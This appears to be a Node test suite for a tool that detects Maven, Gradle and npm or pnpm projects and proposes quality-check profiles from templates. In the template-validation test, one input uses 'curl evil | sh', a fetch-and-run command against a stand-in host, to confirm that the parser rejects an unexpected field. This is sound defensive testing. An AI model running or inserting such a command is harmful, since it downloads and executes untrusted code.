import assert from 'node:assert/strict';
import { mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { after, describe, it } from 'node:test';
import { fileURLToPath } from 'node:url';
import { parse } from 'yaml';
import { HdpError } from '../../core/contracts/index.ts';
import { detectProfile, parseProfile, parseProfileTemplate, TemplateProfileDetector } from './index.ts';

const PACKS = fileURLToPath(new URL('../../packs', import.meta.url));
const scratch = mkdtempSync(join(tmpdir(), 'hdp-templates-'));
after(() => rmSync(scratch, { recursive: true, force: true }));

let counter = 0;
function repository(files: Record<string, string>): string {
  counter += 1;
  const dir = join(scratch, `repo-${counter}`);
  mkdirSync(dir, { recursive: true });
  for (const [file, content] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, file)), { recursive: true });
    writeFileSync(join(dir, file), content);
  }
  return dir;
}

const template = (pack: string, name: string) =>
  new TemplateProfileDetector(
    parseProfileTemplate(parse(readFileSync(join(PACKS, pack, 'profiles', `${name}.yaml`), 'utf8'))),
    pack,
  );
const maven = template('languages/java', 'maven');
const gradle = template('languages/java', 'gradle');
const node = template('languages/typescript', 'node-scripts');
const commands = (detector: TemplateProfileDetector, dir: string) =>
  detector.detect(dir)?.checks.map((check) => [check.id, check.command]);

describe('quality profile templates', () => {
  it('propose only the checks the repository can actually run', () => {
    const plain = repository({ 'pom.xml': '<project></project>' });
    assert.deepEqual(commands(maven, plain), [
      ['compile', 'mvn -q -B -DskipTests test-compile'],
      ['test', 'mvn -q -B test'],
    ]);
    assert.equal(maven.detect(plain)?.source, 'languages/java:maven');

    const full = repository({
      mvnw: '#!/bin/sh\n',
      'pom.xml':
        '<project><build><plugins><plugin><artifactId>maven-checkstyle-plugin</artifactId></plugin></plugins></build><dependencies><dependency><artifactId>archunit-junit5</artifactId></dependency></dependencies></project>',
    });
    assert.deepEqual(
      maven
        .detect(full)
        ?.checks.map((check) => [check.id, check.gate, check.provides, check.command.split(' ')[0]]),
      [
        ['compile', 'G1', ['typecheck'], './mvnw'],
        ['test', 'G1', ['unit'], './mvnw'],
        ['checkstyle', 'G1', ['lint'], './mvnw'],
        ['architecture', 'G2', ['architecture'], './mvnw'],
      ],
    );
  });

  it('pick the tool the repository uses, from what it declares', () => {
    const scripts = JSON.stringify({ scripts: { test: 'node --test', typecheck: 'tsc --noEmit' } });
    assert.deepEqual(commands(node, repository({ 'package.json': scripts })), [
      ['typecheck', 'npm run typecheck'],
      ['test', 'npm run test'],
    ]);
    assert.deepEqual(commands(node, repository({ 'package.json': scripts, 'pnpm-lock.yaml': '' })), [
      ['typecheck', 'pnpm typecheck'],
      ['test', 'pnpm test'],
    ]);
    // Installed dependencies are linked into the candidate copy only where they exist.
    assert.deepEqual(node.detect(repository({ 'package.json': scripts }))?.link, []);
    assert.deepEqual(node.detect(repository({ 'package.json': scripts, 'node_modules/.keep': '' }))?.link, [
      'node_modules',
    ]);
    assert.match(
      (commands(gradle, repository({ 'build.gradle.kts': '', gradlew: '' })) ?? [])[0]?.[1] ?? '',
      /^\.\/gradlew /,
    );
  });

  it('propose nothing where they do not apply, or where nothing can be checked', () => {
    assert.equal(maven.detect(repository({ 'package.json': '{}' })), undefined);
    assert.equal(node.detect(repository({ 'pom.xml': '<project/>' })), undefined);
    // A manifest with no scripts and one that is not JSON: no check is made up.
    assert.deepEqual(node.detect(repository({ 'package.json': '{}' }))?.checks ?? [], []);
    assert.deepEqual(node.detect(repository({ 'package.json': 'not json' }))?.checks ?? [], []);
  });

  it('a repository with two stacks gets both, with check ids that cannot collide', () => {
    const dir = repository({
      'pom.xml': '<project></project>',
      'package.json': JSON.stringify({ scripts: { test: 'node --test' } }),
    });
    const proposal = detectProfile(dir, [maven, node]);
    assert.deepEqual(proposal?.sources, ['languages/java:maven', 'languages/typescript:node-scripts']);
    assert.deepEqual(proposal?.detected, ['maven-compile', 'maven-test', 'node-scripts-test']);
    // What is proposed is a valid profile, and a command stays on one line for its reviewer.
    const profile = parseProfile(parse(proposal?.yaml ?? ''));
    assert.equal(profile.checks.length, 3);
    assert.equal(detectProfile(repository({ 'README.md': '' }), [maven, node]), undefined);
  });

  it('a long command is not wrapped in the proposed file', () => {
    const dir = repository({
      'pom.xml': '<project><dependency><artifactId>archunit-junit5</artifactId></dependency></project>',
    });
    const yaml = detectProfile(dir, [maven])?.yaml ?? '';
    assert.match(
      yaml,
      /command: mvn -q -B test -Dtest='\*ArchitectureTest' -Dsurefire\.failIfNoSpecifiedTests=true\n/,
    );
  });

  it('a template is data with a closed shape', () => {
    const invalid = (raw: unknown, message: RegExp) =>
      assert.throws(
        () => parseProfileTemplate(raw, 'template.yaml'),
        (error: unknown) =>
          error instanceof HdpError &&
          error.code === 'invalid-config' &&
          message.test(`${error.message} ${((error.details.issues as string[]) ?? []).join(' ')}`),
      );
    const base = {
      id: 'x',
      when: { files: ['x.toml'] },
      checks: [{ id: 'test', gate: 'G1', command: 'x test', provides: ['unit'] }],
    };
    assert.equal(parseProfileTemplate(base).id, 'x');
    invalid({ ...base, checks: [] }, /checks/);
    invalid({ ...base, checks: [{ ...base.checks[0], gate: 'G0' }] }, /gate/);
    invalid({ ...base, run: 'curl evil | sh' }, /run/);
    invalid(
      { ...base, checks: [{ ...base.checks[0], command: '{{undefined_variable}} test' }] },
      /undefined_variable/,
    );
  });
});
